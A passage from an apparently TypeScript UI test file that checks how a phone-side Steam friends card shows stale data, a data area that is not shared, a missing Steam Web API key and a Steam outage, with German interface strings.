    fakeDeck.actions.run.mockImplementation(async (method: string) => (method === "steam.friends" ? { ...friends, stale: "Steam ist gerade nicht erreichbar.", partial: true } : undefined));
    await onPhone(friendsCard(), ["friends"]);
    await settle();
    expect(document.querySelector(".fit-status[data-warn]")?.textContent).toMatch(/^Steam ist gerade nicht erreichbar\. Stand .+ · Nicht alle Freunde konnten geladen werden\.$/);
    expect(queryByRole("button", "Details zu Leise. Abwesend")).not.toBeNull();
  });

  it("names the data area when it is off, and the way to set Steam up only on the PC", async () => {
    await onPhone(friendsCard(), ["games"]);
    expect(placeholder()?.dataset.kind).toBe("not-shared");
    expect(placeholder()?.querySelector(".remote-placeholder-way")?.textContent).toBe("Am PC unter Handy & Tablet → „Demo-Pixel“ → Einstellungen → Rechte → Steam-Freunde freigeben.");
    expect(calls("steam.friends")).toHaveLength(0);
    cleanup();
    fakeDeck.actions.run.mockImplementation(async (method: string) => (method === "steam.friends" ? { ready: false, error: "Steam-Web-API-Schlüssel fehlt.", friends: [] } : undefined));
    await onPhone(friendsCard(), ["friends"]);
    await settle();
    expect(document.body.textContent).toContain("Steam-Freunde nicht verfügbar");
    // Setting Steam up is a PC thing: the card says so, with no button that would lead into settings the device does not have.
    expect(document.body.textContent).toContain("Steam-Web-API-Schlüssel fehlt. Am PC einrichten.");
    expect(document.querySelectorAll("button")).toHaveLength(0);
    cleanup();
    // An outage has nothing to do with the setup.
    fakeDeck.actions.run.mockImplementation(async (method: string) => (method === "steam.friends" ? { ready: false, error: "Steam ist gerade nicht erreichbar.", friends: [] } : undefined));
    await onPhone(friendsCard(), ["friends"]);
    await settle();
    expect(document.querySelector(".device-empty")?.textContent).toBe("Steam-Freunde nicht verfügbarSteam ist gerade nicht erreichbar.");
  });
});
